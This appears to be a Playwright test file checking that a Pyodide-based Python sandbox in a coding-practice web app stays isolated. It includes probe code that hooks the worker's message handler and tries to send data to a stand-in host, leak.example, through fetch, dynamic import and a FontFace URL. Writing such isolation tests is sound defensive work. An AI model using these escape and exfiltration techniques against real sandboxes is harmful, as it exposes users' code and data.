import { expect, test, type Page } from '@playwright/test'

async function openProblem(page: Page, index = 0) {
  await page.goto('./#/coding')
  await page
    .getByRole('button', { name: /^Start / })
    .nth(index)
    .click()
  await expect(page.getByText('Python is ready')).toBeVisible({ timeout: 90_000 })
  const editor = page.getByRole('textbox', { name: 'Solution code' })
  const output = page.getByRole('region', { name: 'Output' })
  const run = async (code: string, done: string) => {
    await editor.click()
    await page.keyboard.press('ControlOrMeta+a')
    await page.keyboard.insertText(code)
    // The completion list may open over the buttons below the editor.
    await page.keyboard.press('Escape')
    await page.getByRole('button', { name: 'Run', exact: true }).click()
    await expect(output).toContainText(done, { timeout: 90_000 })
  }
  return { run, output }
}

const probe = `import js
for name in ["indexedDB", "caches", "XMLHttpRequest", "WebSocket", "Worker", "importScripts"]:
    print(name, hasattr(js, name))
import numpy
print("packages load")
`

test('Python in the worker cannot reach stored data or the network', async ({ page }) => {
  const { run, output } = await openProblem(page)
  await run(probe, 'packages load')
  for (const name of [
    'indexedDB',
    'caches',
    'XMLHttpRequest',
    'WebSocket',
    'Worker',
    'importScripts',
  ]) {
    await expect(output).toContainText(`${name} False`)
  }
})

// Freeing a long chain of objects exhausts the WebAssembly stack, after which Pyodide refuses
// every call.
const crash = `class Node:
    def __init__(self, next=None):
        self.next = next

def build(n):
    head = None
    for _ in range(n):
        head = Node(head)

build(100000)
`

test('Python works again after code crashes it', async ({ page }) => {
  const { run, output } = await openProblem(page)
  await run(crash, 'Python crashed and is starting again')
  await expect(output).toContainText('long chain of linked objects')
  await run('print("hello")', 'hello')
})

// The example from #10: code that hooks the worker would see the solutions of other problems.
const hook = `import builtins, js
from pyodide.ffi import create_proxy

handler = js.self.onmessage
js.self.onmessage = create_proxy(lambda event: handler(event))
builtins.hooked = True
print("hook set")
`

const look = `import builtins
print("hooked" if hasattr(builtins, "hooked") else "clean", "run")
`

test("what a problem's code leaves in Python is gone in the next problem", async ({ page }) => {
  const first = await openProblem(page)
  await first.run(hook, 'hook set')
  await first.run(look, ' run')
  await expect(first.output).toContainText('hooked run')

  const second = await openProblem(page, 1)
  await second.run(look, ' run')
  await expect(second.output).toContainText('clean run')
})

const leak = `import js
for way in ["js.eval(\\"import('https://leak.example/eval.js')\\")",
            "js.fetch('https://leak.example/fetch')",
            "js.FontFace.new('f', 'url(https://leak.example/font)').load()"]:
    try:
        eval(way)
    except Exception as error:
        print(type(error).__name__)
print("tried")
`

test('Python cannot send anything to another site', async ({ page, context }) => {
  const sent: string[] = []
  await context.route('https://leak.example/**', (route) => {
    sent.push(route.request().url())
    return route.abort()
  })
  const { run } = await openProblem(page)
  await run(leak, 'tried')
  // An import() fails later than the run; give it time to reach the network.
  await page.waitForTimeout(2000)
  expect(sent).toEqual([])
})
